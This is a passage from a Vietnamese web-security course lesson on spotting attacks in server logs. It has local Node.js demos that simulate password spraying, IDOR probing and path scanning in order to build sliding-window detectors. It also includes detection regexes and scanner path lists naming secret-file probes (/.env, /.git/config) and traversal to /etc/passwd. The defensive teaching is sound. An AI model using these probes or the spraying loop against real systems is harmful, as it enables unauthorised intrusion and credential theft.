<li><strong>MOVEit Transfer (tháng 5/2023 — <code>CVE-2023-34362</code>, SQL injection):</strong> Kẻ xấu dùng script tự động dò các máy chủ MOVEit mở ra Internet rồi thả một web shell mang tên <code>human2.aspx</code> (được Mandiant định danh là <strong>LEMURLOOT</strong>). Các yêu cầu truy cập bất thường tới <code>/human2.aspx</code> xuất hiện ngay trong access log máy chủ web, và cả Progress Software lẫn CISA đều khuyến nghị đội phòng thủ rà tìm tệp <code>human2.aspx</code> cùng log truy cập tới nó làm dấu vết xâm nhập (IoC) trọng tâm. <em>Cách phòng:</em> giám sát đường dẫn bất thường, tệp web shell mới xuất hiện và hành vi truy cập lạ giúp phát hiện sớm thay vì chờ tới khi nhận thư đòi tiền chuộc.</li>
</ul>

<h3>3. Tăng đột biến 401 và 403 — phân biệt Brute Force, Password Spraying và IDOR</h3>
<p>Trong gần như mọi API backend, hai mã trạng thái HTTP mang tín hiệu bảo mật giàu giá trị nhất là:</p>
<ul>
<li><strong><code>401 Unauthorized</code> (Chưa xác thực):</strong> Máy chủ không công nhận danh tính người gọi — sai mật khẩu, JWT hết hạn hoặc bị sửa, thiếu cookie phiên, hoặc phiên đã bị thu hồi (như <code>401 SESSION_REVOKED</code>). Thi thoảng có một mã <code>401</code> là hoàn toàn bình thường (người dùng gõ nhầm mật khẩu hoặc mở lại tab cũ). Nhưng một <em>đợt tăng vọt</em> <code>401</code> báo hiệu hoặc code frontend vừa deploy có lỗi vòng lặp, hoặc hệ thống xác thực đang bị tấn công.</li>
<li><strong><code>403 Forbidden</code> (Bị từ chối quyền):</strong> Máy chủ <em>biết rõ</em> người dùng đã đăng nhập là ai, và dứt khoát từ chối hành động — ví dụ đọc đơn hàng của người khác, gọi route admin bằng tài khoản sinh viên, hoặc hoàn tất upload bằng key của người khác (<code>403 KEY_NOT_OWNED</code>). Trên giao diện làm tử tế, người dùng bình thường rất hiếm khi bấm nhầm gây <code>403</code> liên tiếp vì các nút không có quyền vốn đã không hiển thị. Do đó, một tài khoản đã đăng nhập mà bắn ra chuỗi <code>403</code> liên tiếp là tín hiệu cực mạnh của <strong>dò IDOR / BOLA</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Bài 3.1</a>) hoặc <strong>dò leo thang đặc quyền (privilege escalation probing)</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-3-2-vai-tro">Bài 3.2</a>).</li>
</ul>

<p>Để nhận diện đúng từng kiểu tấn công — thay vì gom tất cả <code>401</code> vào một con số mù mờ — hãy gom đếm theo <strong>bốn trục phát hiện tách bạch năm kiểu tấn công khác nhau</strong> (lưu ý sự khác biệt giữa <em>password spraying</em> và <em>credential stuffing</em> đã học ở <a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Bài 4.4</a>):</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">1 IP &rarr; 1 tài khoản (nhiều 401)</span><span class="lz-v"><strong>Brute force (dò mật khẩu trực diện):</strong> thử liên tiếp nhiều mật khẩu vào một tài khoản đích. Bắt bằng bộ đếm cửa sổ trượt theo cặp <code>(ip, account)</code> kết hợp giới hạn tốc độ đăng nhập (<a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Bài 4.4</a>).</span></div>
<div class="lz-layer"><span class="lz-k">1 IP &rarr; nhiều tài khoản (1 mật khẩu phổ biến)</span><span class="lz-v"><strong>Password spraying (rải mật khẩu):</strong> thử 1–2 mật khẩu phổ biến (như <code>Password123!</code>) trên hàng chục tài khoản để mỗi tài khoản chỉ sai đúng 1 lần — lách trọn cơ chế khoá sau 5 lần sai! Bắt bằng cách đếm <strong>số tài khoản khác nhau bị sai từ cùng một IP</strong>.</span></div>
<div class="lz-layer"><span class="lz-k">Nhiều IP &rarr; nhiều tài khoản (cặp lộ, mỗi tài khoản 1 lần)</span><span class="lz-v"><strong>Credential stuffing (nhồi thông tin đăng nhập bị lộ):</strong> bắn danh sách cặp email/mật khẩu lộ từ các vụ rò rỉ khác, thường chỉ thử mỗi tài khoản đúng 1 lần và phân tán qua rất nhiều IP proxy. Vì từng IP lẫn từng tài khoản đều rất ít lần sai, kiểu này lộ rõ qua <strong>tỉ lệ <code>401</code> thất bại tăng vọt bất thường</strong> kết hợp lưu lượng phân tán vượt đường nền (và các lần <code>200 OK</code> từ IP/ASN lạ).</span></div>
<div class="lz-layer"><span class="lz-k">Nhiều IP &rarr; 1 hoặc nhiều tài khoản (đột biến tổng)</span><span class="lz-v"><strong>Distributed botnet attack (tấn công phân tán):</strong> mỗi IP proxy chỉ gửi 1–2 request để nằm dưới ngưỡng từng IP. Bắt bằng <strong>ngưỡng bất thường tổng <code>401</code> toàn hệ thống (global baseline)</strong> so với nhịp bình thường.</span></div>
<div class="lz-layer"><span class="lz-k">1 user đã đăng nhập &rarr; nhiều 403</span><span class="lz-v"><strong>IDOR / dò đặc quyền:</strong> người dùng đã có phiên cố đổi ID liên tiếp (<code>/api/orders/1002</code>, <code>1003</code>, <code>1004</code>...) hoặc thử gọi <code>/api/admin/*</code>. Bắt bằng cách đếm <strong>số đường dẫn khác nhau bị 403 trên từng <code>userId</code></strong>.</span></div>
</div>

<div class="callout warn"><strong>Nguyên tắc đạo đức &amp; an toàn cho mọi demo trong bài:</strong> Toàn bộ kịch bản mô phỏng tấn công dưới đây CHỈ chạy cục bộ trên máy chủ HTTP tạm do chính bạn dựng tại <code>127.0.0.1</code> (loopback) và tự tắt ngay bằng <code>server.close()</code>. Tuyệt đối không chạy script rải mật khẩu, brute force hay quét đường dẫn vào bất kỳ máy chủ, website hay hệ thống trường học/công ty nào mà bạn không sở hữu hoặc chưa có văn bản cho phép kiểm thử.</div>

<div class="callout danger"><strong>Cảnh báo giả lập lab — tuyệt đối KHÔNG sao chép <code>x-trusted-client-ip</code> hay <code>x-demo-user</code> vào mã thật!</strong> Trong Demo 1 và Demo 2 dưới đây, script kiểm thử cục bộ tự gửi hai header này chỉ để giả lập nhiều địa chỉ IP và người dùng khác nhau trên <code>127.0.0.1</code>. Ngoài đời thật, bất kỳ client nào cũng có thể tự bịa mọi header HTTP. Trong production, danh tính <code>userId</code> luôn phải lấy từ session phía máy chủ hoặc JWT đã xác minh chữ ký, còn IP khách chỉ được lấy từ reverse proxy tin cậy cấu hình đúng (xem hộp Bẫy ngay sau Demo 1).</div>

<p>Giờ hãy chạy Demo 1 để thấy tận mắt các kịch bản này trên máy bạn. Ghi chú cú pháp JavaScript nhanh trước khi đọc mã: <code>new Map()</code> lưu cặp khoá–giá trị theo IP hoặc <code>userId</code> (<code>map.get(k)</code>, <code>map.set(k, v)</code>); <code>new Set(array)</code> tự lọc trùng nên <code>distinctEmails.size</code> cho biết đúng số tài khoản <em>khác nhau</em> mà một IP vừa nhắm vào; còn <code>list.shift()</code> bỏ các mốc thời gian cũ hơn 60 giây ở đầu mảng để tạo thành <strong>cửa sổ trượt (sliding window)</strong>.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-2-phat-hien/01-detect-401-403-spikes.mjs</span>
<span class="tok-comment">// Demo cục bộ trên 127.0.0.1:18592 — phát hiện tăng đột biến 401 (rải mật khẩu / đợt phân tán)</span>
<span class="tok-comment">// và 403 (dò IDOR / đặc quyền) bằng bộ phát hiện cửa sổ trượt.</span>
import http from 'node:http';

const PORT = 18592;
const WINDOW_MS = 60_000;

<span class="tok-comment">// Bộ nhớ trạng thái cửa sổ trượt (sliding window)</span>
const authFailuresByIp = new Map(); <span class="tok-comment">// ip -&gt; [{ ts, email }]</span>
const authzDenialsByUser = new Map(); <span class="tok-comment">// userId -&gt; [{ ts, path }]</span>
const global401Timestamps = [];
const alerts = [];

function pruneOld(list, now) {
  while (list.length &gt; 0 &amp;&amp; now - list[0].ts &gt; WINDOW_MS) {
    list.shift();
  }
}

function record401(ip, email, requestId) {
  const now = Date.now();
  if (!authFailuresByIp.has(ip)) authFailuresByIp.set(ip, []);
  const list = authFailuresByIp.get(ip);
  list.push({ ts: now, email });
  pruneOld(list, now);

  global401Timestamps.push({ ts: now });
  pruneOld(global401Timestamps, now);

  const distinctEmails = new Set(list.map((e) =&gt; e.email));
  if (distinctEmails.size &gt;= 5) {
    alerts.push({
      severity: 'HIGH',
      rule: 'PASSWORD_SPRAYING',
      ip,
      distinctAccounts: distinctEmails.size,
      total401: list.length,
      sampleRequestId: requestId,
    });
  }

  <span class="tok-comment">// Dùng === để chỉ báo một lần khi vừa chạm ngưỡng (dedup thô);</span>
  <span class="tok-comment">// thực tế dùng &gt;= kèm cửa sổ cooldown như Demo 3.</span>
  if (global401Timestamps.length === 12) {
    alerts.push({
      severity: 'HIGH',
      rule: 'GLOBAL_401_SPIKE',
      total401InWindow: global401Timestamps.length,
      sampleRequestId: requestId,
    });
  }
}

function record403(userId, path, requestId) {
  const now = Date.now();
  if (!authzDenialsByUser.has(userId)) authzDenialsByUser.set(userId, []);
  const list = authzDenialsByUser.get(userId);
  list.push({ ts: now, path });
  pruneOld(list, now);

  const distinctPaths = new Set(list.map((e) =&gt; e.path));
  if (distinctPaths.size &gt;= 4) {
    alerts.push({
      severity: 'HIGH',
      rule: 'IDOR_OR_AUTHZ_PROBING',
      userId,
      distinctDeniedPaths: distinctPaths.size,
      total403: list.length,
      sampleRequestId: requestId,
    });
  }
}

<span class="tok-comment">// Dữ liệu user và đơn hàng giả lập cho lab ngoại tuyến</span>
const USERS = {
  'an@fpt.demo': { id: 'u-101', pass: 'AnStrong!2026', role: 'student' },
  'binh@fpt.demo': { id: 'u-102', pass: 'BinhStrong!2026', role: 'student' },
  'chi@fpt.demo': { id: 'u-103', pass: 'ChiStrong!2026', role: 'student' },
  'dung@fpt.demo': { id: 'u-104', pass: 'DungStrong!2026', role: 'student' },
  'em@fpt.demo': { id: 'u-105', pass: 'EmStrong!2026', role: 'student' },
};
const ORDERS = { '1001': 'u-101', '1002': 'u-102', '1003': 'u-103', '1004': 'u-104', '1005': 'u-105' };

let reqCounter = 0;

function readJson(req) {
  return new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (chunk) =&gt; { raw += chunk; });
    req.on('end', () =&gt; {
      try { resolve(JSON.parse(raw || '{}')); } catch { resolve({}); }
    });
  });
}

const server = http.createServer(async (req, res) =&gt; {
  const requestId = 'req-' + String(++reqCounter).padStart(4, '0');
  <span class="tok-comment">// CHỈ GIẢ LẬP LAB: ngoài thực tế KHÔNG tin header IP do client gửi; phải lấy từ proxy tin cậy.</span>
  const clientIp = req.headers['x-trusted-client-ip'] || req.socket.remoteAddress;
  const url = new URL(req.url, 'http://127.0.0.1');

  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/login') {
    const body = await readJson(req);
    const user = USERS[body.email];
    if (!user || user.pass !== body.password) {
      record401(clientIp, body.email || 'unknown', requestId);
      res.writeHead(401, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ error: 'INVALID_CREDENTIALS', requestId }));
    }
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ ok: true, userId: user.id, requestId }));
  }

  if (req.method === 'GET' &amp;&amp; url.pathname.startsWith('/api/orders/')) {
    <span class="tok-comment">// CHỈ GIẢ LẬP LAB: ngoài thực tế phải lấy userId từ session phía máy chủ hoặc JWT đã xác minh!</span>
    const userId = req.headers['x-demo-user'] || '';
    const orderId = url.pathname.split('/').pop();
    if (!userId) {
      record401(clientIp, 'no-session', requestId);
      res.writeHead(401, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ error: 'UNAUTHENTICATED', requestId }));
    }
    if (ORDERS[orderId] !== userId) {
      record403(userId, url.pathname, requestId);
      res.writeHead(403, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ error: 'FORBIDDEN_NOT_OWNER', requestId }));
    }
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ orderId, owner: userId, requestId }));
  }

  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ error: 'NOT_FOUND', requestId }));
});

async function runSimulation() {
  const base = &#96;http://127.0.0.1:&#36;{PORT}&#96;;

  console.log('=== PHASE 1: Normal user traffic (1 typo + valid reads) ===');
  await fetch(&#96;&#36;{base}/api/login&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-trusted-client-ip': '203.0.113.10' },
    body: JSON.stringify({ email: 'an@fpt.demo', password: 'wrong-once-by-mistake' }),
  });
  await fetch(&#96;&#36;{base}/api/login&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-trusted-client-ip': '203.0.113.10' },
    body: JSON.stringify({ email: 'an@fpt.demo', password: 'AnStrong!2026' }),
  });
  await fetch(&#96;&#36;{base}/api/orders/1001&#96;, {
    headers: { 'x-demo-user': 'u-101', 'x-trusted-client-ip': '203.0.113.10' },
  });
  console.log('Alerts after normal traffic:', alerts.length);

  console.log('&#92;n=== PHASE 2: Password spraying (1 IP tries 1 password across 5 accounts) ===');
  for (const email of Object.keys(USERS)) {
    const r = await fetch(&#96;&#36;{base}/api/login&#96;, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-trusted-client-ip': '198.51.100.77' },
      body: JSON.stringify({ email, password: 'Password123!' }),
    });
    console.log(&#96;  Spray &#36;{email} -&gt; HTTP &#36;{r.status}&#96;);
  }

  console.log('&#92;n=== PHASE 3: IDOR probing (logged-in u-101 probes 4 others orders) ===');
  for (const oid of ['1002', '1003', '1004', '1005']) {
    const r = await fetch(&#96;&#36;{base}/api/orders/&#36;{oid}&#96;, {
      headers: { 'x-demo-user': 'u-101', 'x-trusted-client-ip': '203.0.113.10' },
    });
    console.log(&#96;  Probe /api/orders/&#36;{oid} as u-101 -&gt; HTTP &#36;{r.status}&#96;);
  }

  console.log('&#92;n=== PHASE 4: Distributed 401 wave (6 botnet IPs, 1 attempt each) ===');
  for (let i = 1; i &lt;= 6; i++) {
    await fetch(&#96;&#36;{base}/api/login&#96;, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-trusted-client-ip': &#96;192.0.2.&#36;{i}&#96; },
      body: JSON.stringify({ email: 'an@fpt.demo', password: &#96;Guess#&#36;{i}&#96; }),
    });
  }

  console.log('&#92;n=== DETECTED SECURITY ALERTS ===');
  for (const alert of alerts) {
    console.log(JSON.stringify(alert));
  }
}

server.listen(PORT, '127.0.0.1', async () =&gt; {
  try {
    await runSimulation();
  } finally {
    server.close();
  }
});</code></pre>
<div class="out">=== PHASE 1: Normal user traffic (1 typo + valid reads) ===
Alerts after normal traffic: 0

=== PHASE 2: Password spraying (1 IP tries 1 password across 5 accounts) ===
  Spray an@fpt.demo -&gt; HTTP 401
  Spray binh@fpt.demo -&gt; HTTP 401
  Spray chi@fpt.demo -&gt; HTTP 401
  Spray dung@fpt.demo -&gt; HTTP 401
  Spray em@fpt.demo -&gt; HTTP 401

=== PHASE 3: IDOR probing (logged-in u-101 probes 4 others orders) ===
  Probe /api/orders/1002 as u-101 -&gt; HTTP 403
  Probe /api/orders/1003 as u-101 -&gt; HTTP 403
  Probe /api/orders/1004 as u-101 -&gt; HTTP 403
  Probe /api/orders/1005 as u-101 -&gt; HTTP 403

=== PHASE 4: Distributed 401 wave (6 botnet IPs, 1 attempt each) ===

=== DETECTED SECURITY ALERTS ===
{"severity":"HIGH","rule":"PASSWORD_SPRAYING","ip":"198.51.100.77","distinctAccounts":5,"total401":5,"sampleRequestId":"req-0008"}
{"severity":"HIGH","rule":"IDOR_OR_AUTHZ_PROBING","userId":"u-101","distinctDeniedPaths":4,"total403":4,"sampleRequestId":"req-0012"}
{"severity":"HIGH","rule":"GLOBAL_401_SPIKE","total401InWindow":12,"sampleRequestId":"req-0018"}</div>

<p>Đọc kỹ kết quả ở 4 pha. Ở Pha 1, người dùng gõ nhầm mật khẩu một lần rồi đăng nhập đúng và đọc đơn của mình — <strong>0 cảnh báo</strong>, không làm phiền đội vận hành. Ở Pha 2, kẻ xấu chỉ thử đúng <em>một</em> mật khẩu sai cho mỗi tài khoản nên luật "khoá sau 5 lần sai" sẽ im re, nhưng bộ đếm số email khác nhau theo IP bắt gọn <code>PASSWORD_SPRAYING</code>. Ở Pha 3, <code>u-101</code> dò bốn đơn hàng của người khác liền nổ <code>IDOR_OR_AUTHZ_PROBING</code>. Còn Pha 4 tản đòn ra 6 IP botnet (mỗi IP chỉ thử 1 lần) để lách ngưỡng từng IP nhưng vẫn bị trục tổng toàn hệ thống bắt bằng <code>GLOBAL_401_SPIKE</code>. Lưu ý vì sao dòng <code>global401Timestamps.length === 12</code> dùng <code>===</code> thay vì <code>&gt;=</code>: dùng <code>===</code> để chỉ báo đúng một lần khi vừa chạm ngưỡng (dedup thô); ngoài thực tế ta dùng <code>&gt;=</code> kèm cửa sổ cooldown như Demo 3. Mọi cảnh báo đều kèm <code>sampleRequestId</code> để bạn tra thẳng về đúng dòng log.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — đọc <code>req.socket.remoteAddress</code> sau nginx, hoặc tưởng chỉ đặt <code>X-Real-IP</code> là đủ chặn giả mạo với Express <code>trust proxy</code>.</strong> Trên VPS chạy Docker sau <a href="/courses/nginx">nginx</a>, <code>req.socket.remoteAddress</code> mà Express thấy <em>luôn luôn</em> là <code>127.0.0.1</code> hoặc IP cầu nối Docker (như <code>172.18.0.x</code>). Nếu gom đếm theo IP đó, toàn bộ người dùng thật bị dồn chung một giỏ — chỉ vài người gõ nhầm mật khẩu cũng kích hoạt cảnh báo giả hoặc khoá nhầm cả trang web. Đi sang thái cực ngược lại là đọc bừa IP đầu tiên trong <code>X-Forwarded-For</code> cũng hỏng nặng: kẻ xấu chỉ cần tự gửi <code>X-Forwarded-For: 1.1.1.1</code>, <code>2.2.2.2</code>, <code>3.3.3.3</code> cho từng request là nằm dưới mọi ngưỡng theo IP mãi mãi! Đáng chú ý hơn, một lỗi vá nửa vời rất hay gặp là chỉ đặt <code>proxy_set_header X-Real-IP &#36;remote_addr;</code> ở nginx rồi bật <code>app.set('trust proxy', 1)</code> trong Express: <strong><code>req.ip</code> của Express chỉ đọc <code>X-Forwarded-For</code>, KHÔNG đọc <code>X-Real-IP</code>!</strong> Do nginx không ghi đè <code>X-Forwarded-For</code>, header giả do client gửi vẫn đi xuyên qua nginx và tiếp tục đánh lừa <code>req.ip</code>. <strong>Cách sửa đúng:</strong> chặn truy cập trực tiếp từ Internet vào cổng nội bộ của Express, rồi chọn một trong hai cách nhất quán: (a) ở nginx ghi đè <code>proxy_set_header X-Forwarded-For &#36;remote_addr;</code> (hoặc dùng <code>proxy_set_header X-Forwarded-For &#36;proxy_add_x_forwarded_for;</code> đi kèm <code>app.set('trust proxy', 1)</code> đúng bằng số tầng proxy tin cậy — tuyệt đối không đặt <code>trust proxy: true</code>), <em>hoặc</em> (b) tắt <code>trust proxy</code> và đọc thẳng <code>req.headers['x-real-ip']</code> do <code>proxy_set_header X-Real-IP &#36;remote_addr;</code> ghi đè.</p></div>

<h3>4. Quét đường dẫn (Path Scanning) và bẫy mồi (Canary / Honey Route)</h3>
<p>Trước khi khai thác một web app, kẻ xấu luôn chạy bước trinh sát (<em>reconnaissance</em>): dùng công cụ tự động như <code>ffuf</code>, <code>gobuster</code>, <code>feroxbuster</code> hay <code>nuclei</code> bắn từ điển hàng trăm tới hàng nghìn đường dẫn thử vào tên miền của bạn. Hãy liên tưởng tới <strong>tên trộm đi dọc hành lang chung cư, xoay thử từng tay nắm cửa và lật từng tấm thảm chùi chân</strong> xem có căn hộ nào quên khoá hoặc giấu chìa khoá dự phòng hay không.</p>
<p>Trên một VPS chạy Node.js hay Spring Boot, máy quét đường dẫn (<em>path scanner</em>) thường nhắm vào ba nhóm mục tiêu quen thuộc:</p>
<ul>
<li><strong>Tệp bí mật và kho mã vô tình phơi ra ngoài:</strong> <code>/.env</code>, <code>/.env.production</code>, <code>/.git/config</code>, <code>/docker-compose.yml</code>, <code>/backup.sql</code>, <code>/database.zip</code> (xem lại <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Bài 7.1</a>).</li>
<li><strong>Trang quản trị, CMS hoặc bảng gỡ lỗi quên tắt:</strong> <code>/wp-login.php</code>, <code>/phpmyadmin</code>, <code>/actuator/env</code>, <code>/actuator/heapdump</code>, <code>/debug/vars</code>, <code>/server-status</code>.</li>
<li><strong>Thử đi ngược thư mục &amp; chèn mã (Path traversal):</strong> <code>/../../etc/passwd</code>, <code>/%2e%2e/%2e%2e/etc/passwd</code> (xem lại <a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">Bài 1.3</a>). <em>Chi tiết rất dễ dính bẫy:</em> <code>new URL(req.url).pathname</code> trong Node.js (và biến <code>&#36;uri</code> của nginx) sẽ chuẩn hoá sạch <code>../</code> và <code>%2e%2e</code> trước khi luật phát hiện kịp nhìn thấy — vì vậy mẫu bắt path traversal phải chạy trên <code>req.url</code> thô (kèm giải mã URL một lần), còn trong log nginx phải ghi <code>&#36;request_uri</code> mới giữ nguyên chuỗi gốc.</li>
</ul>

<p><strong>Vì sao chỉ đếm tổng số <code>404</code> là chưa đủ:</strong> Một sinh viên bấm vào đường link cũ từ Google hoặc tải trang có 1 ảnh hỏng cũng tạo ra vài mã <code>404</code> bình thường. Để tách người dùng thật khỏi bot quét, hãy kết hợp <strong>hai tín hiệu sắc bén hơn</strong>:</p>
<ol>
<li><strong>Đường dẫn bẫy mồi nhạy cảm (canary / honey path):</strong> Không một trình duyệt hay người dùng bình thường nào tự dưng gõ <code>/.git/config</code>, <code>/.env</code> hay <code>/actuator/heapdump</code> trên web Node.js của bạn. Chỉ cần chạm đúng <em>một</em> lần vào mẫu đường dẫn nhạy cảm là đủ chắc chắn đó là máy quét — ghi nhận cú chạm lẻ tẻ đầu tiên ở mức <code>LOW</code> (chỉ vào báo cáo ngày), và nâng lên <code>MEDIUM</code> nếu cùng IP tiếp tục dò nhiều đường dẫn bẫy hoặc <code>HIGH</code> khi bùng phát quét thư mục.</li>
<li><strong>Đợt tăng số đường dẫn <code>404</code> KHÁC NHAU (distinct 404 burst):</strong> Người dùng bấm F5 ở một trang hỏng sẽ gọi cùng <em>một</em> URL 3 lần (<code>distinctPaths = 1</code>). Máy quét thư mục sẽ gọi hàng chục đường dẫn <em>khác nhau</em> trong vài chục giây (<code>distinctPaths &gt;= 8</code> hoặc <code>15</code> trong 60 giây).</li>
</ol>
<p>Một chi tiết hay bị bỏ quên không kém là <strong>nội dung phản hồi <code>404</code> trả về cho kẻ quét</strong>. Nếu hàm đọc tệp bị lỗi rồi trả thẳng chuỗi <code>ENOENT: no such file or directory, open '/srv/labflow-api/public/.env'</code>, bạn vừa tự khai báo cấu trúc thư mục thật trên máy chủ cho kẻ xấu! Luôn trả phản hồi đồng nhất, tối giản dạng <code>{"error":"Not Found","requestId":"..."}</code> ra ngoài, còn đường dẫn đầy đủ và ngữ cảnh chỉ ghi riêng trong log nội bộ. Chạy Demo 2 trên <code>127.0.0.1:18593</code> để kiểm chứng phản hồi <code>404</code> hở thông tin vs đã vá, bắt path traversal trên <code>req.url</code> thô, và nâng bậc nghiêm trọng từ <code>LOW</code> &rarr; <code>MEDIUM</code> &rarr; <code>HIGH</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-2-phat-hien/02-detect-path-scanning.mjs</span>
<span class="tok-comment">// Demo cục bộ trên 127.0.0.1:18593 — phát hiện dò đường dẫn mồi (canary), path traversal thô</span>
<span class="tok-comment">// và quét thư mục, đồng thời so sánh 404 làm lộ đường dẫn nội bộ vs 404 đồng nhất an toàn.</span>
import http from 'node:http';

const PORT = 18593;
const WINDOW_MS = 60_000;

<span class="tok-comment">// Các đường dẫn đã chuẩn hoá tín hiệu cao mà trình duyệt bình thường không bao giờ gọi trên app Node.js</span>
const CANARY_PATTERNS = [
  /^&#92;/&#92;.env(&#92;..+)?&#36;/i,
  /^&#92;/&#92;.git(&#92;/|&#36;)/i,
  /^&#92;/wp-(login|admin|config)/i,
  /^&#92;/phpmyadmin/i,
  /^&#92;/actuator&#92;/(env|heapdump)/i,
];

<span class="tok-comment">// Kiểm trên req.url thô (và decode một lần) vì new URL(req.url).pathname</span>
<span class="tok-comment">// đã chuẩn hoá sạch ../ và %2e%2e trước khi hàm xử lý kịp thấy!</span>
const TRAVERSAL_PATTERN = /(^|&#92;/)&#92;.&#92;.(&#92;/|&#92;&#92;|&#36;)/;

const notFoundByIp = new Map(); <span class="tok-comment">// ip -&gt; [{ ts, path }]</span>
const canaryHitsByIp = new Map(); <span class="tok-comment">// ip -&gt; [ts]</span>
const detections = [];

function decodeOnce(raw) {
  try {
    return decodeURIComponent(raw);
  } catch {
    return raw;
  }
}

function inspectNotFound(ip, pathname, rawUrl, requestId) {
  const now = Date.now();
  const isTraversal = TRAVERSAL_PATTERN.test(rawUrl) || TRAVERSAL_PATTERN.test(decodeOnce(rawUrl));
  const isCanary = CANARY_PATTERNS.some((re) =&gt; re.test(pathname)) || isTraversal;

  if (isCanary) {
    if (!canaryHitsByIp.has(ip)) canaryHitsByIp.set(ip, []);
    const hits = canaryHitsByIp.get(ip);
    hits.push(now);
    while (hits.length &gt; 0 &amp;&amp; now - hits[0] &gt; WINDOW_MS) hits.shift();

    <span class="tok-comment">// Cú dò lẻ tẻ đầu tiên -&gt; LOW (báo cáo ngày); cùng IP lặp lại -&gt; nâng lên MEDIUM</span>
    const severity = hits.length &gt;= 2 ? 'MEDIUM' : 'LOW';
    detections.push({
      severity,
      rule: 'SENSITIVE_PATH_CANARY_PROBE',
      ip,
      path: isTraversal ? rawUrl : pathname,
      canaryHitsInWindow: hits.length,
      requestId,
    });
  }

  if (!notFoundByIp.has(ip)) notFoundByIp.set(ip, []);
  const list = notFoundByIp.get(ip);
  list.push({ ts: now, path: isTraversal ? rawUrl : pathname });
  while (list.length &gt; 0 &amp;&amp; now - list[0].ts &gt; WINDOW_MS) list.shift();

  const distinctPaths = new Set(list.map((e) =&gt; e.path));
  <span class="tok-comment">// Dùng === để chỉ báo một lần khi vừa chạm ngưỡng (dedup thô);</span>
  <span class="tok-comment">// thực tế dùng &gt;= kèm cửa sổ cooldown như Demo 3.</span>
  if (distinctPaths.size === 8) {
    detections.push({
      severity: 'HIGH',
      rule: 'DIRECTORY_ENUMERATION_BURST',
      ip,
      distinct404Paths: distinctPaths.size,
      requestId,
    });
  }
}

let reqSeq = 0;

const server = http.createServer((req, res) =&gt; {
  const requestId = 'scan-' + String(++reqSeq).padStart(4, '0');
  <span class="tok-comment">// CHỈ GIẢ LẬP LAB: ngoài thực tế KHÔNG tin header IP do client gửi; phải lấy từ proxy tin cậy.</span>
  const clientIp = req.headers['x-trusted-client-ip'] || req.socket.remoteAddress;
  const rawUrl = req.url || '/';
  const pathname = new URL(rawUrl, 'http://127.0.0.1').pathname;

  if (pathname === '/api/health') {
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ status: 'ok' }));
  }

  <span class="tok-comment">// Route cố ý có lỗi để so sánh: làm lộ đường dẫn thư mục thật của máy chủ</span>
  if (pathname.startsWith('/leaky-static/')) {
    const file = pathname.slice('/leaky-static/'.length);
    res.writeHead(404, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({
      error: &#96;ENOENT: no such file or directory, open '/srv/labflow-api/public/&#36;{file}'&#96;,
    }));
  }

  <span class="tok-comment">// Bộ xử lý 404 an toàn: phản hồi tối giản ra ngoài, ghi đủ ngữ cảnh vào log nội bộ</span>
  inspectNotFound(clientIp, pathname, rawUrl, requestId);
  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ error: 'Not Found', requestId }));
});

<span class="tok-comment">// Gửi đường dẫn thô không để phía client chuẩn hoá URL (tương đương curl --path-as-is)</span>
function rawGet(rawPath, ip) {
  return new Promise((resolve, reject) =&gt; {
    http.get(
      { hostname: '127.0.0.1', port: PORT, path: rawPath, headers: { 'x-trusted-client-ip': ip } },
      (res) =&gt; {
        res.resume();
        res.on('end', () =&gt; resolve(res.statusCode));
      },
    ).on('error', reject);
  });
}

async function runDemo() {
  const base = &#96;http://127.0.0.1:&#36;{PORT}&#96;;

  console.log('=== 1. Leaky vs Hardened 404 response ===');
  const leaky = await fetch(&#96;&#36;{base}/leaky-static/.env&#96;, {
    headers: { 'x-trusted-client-ip': '198.51.100.20' },
  });
  console.log('Leaky 404 body   :', await leaky.text());

  const safe = await fetch(&#96;&#36;{base}/.env&#96;, {
    headers: { 'x-trusted-client-ip': '198.51.100.20' },
  });
  console.log('Hardened 404 body:', await safe.text());

  console.log('&#92;n=== 2. Normal user hits 1 valid route + 2 broken links ===');
  await fetch(&#96;&#36;{base}/api/health&#96;, { headers: { 'x-trusted-client-ip': '203.0.113.5' } });
  await fetch(&#96;&#36;{base}/favicon.ico&#96;, { headers: { 'x-trusted-client-ip': '203.0.113.5' } });
  await fetch(&#96;&#36;{base}/old-article-2024&#96;, { headers: { 'x-trusted-client-ip': '203.0.113.5' } });
  console.log('Detections triggered by normal user (203.0.113.5):',
    detections.filter((d) =&gt; d.ip === '203.0.113.5').length);

  console.log('&#92;n=== 3. Automated scanner probes sensitive files, traversal &amp; enumerates paths ===');
  const scannerPaths = [
    '/.git/config',
    '/wp-login.php',
    '/%2e%2e/%2e%2e/etc/passwd',
    '/admin',
    '/backup.sql',
    '/api/internal',
    '/debug',
    '/metrics',
    '/config.json',
  ];
  for (const p of scannerPaths) {
    await rawGet(p, '198.51.100.99');
  }

  console.log('&#92;n=== DETECTED SCANNER EVENTS ===');
  for (const d of detections) {
    console.log(JSON.stringify(d));
  }
}

server.listen(PORT, '127.0.0.1', async () =&gt; {
  try {
    await runDemo();
  } finally {
    server.close();
  }
});</code></pre>
<div class="out">=== 1. Leaky vs Hardened 404 response ===
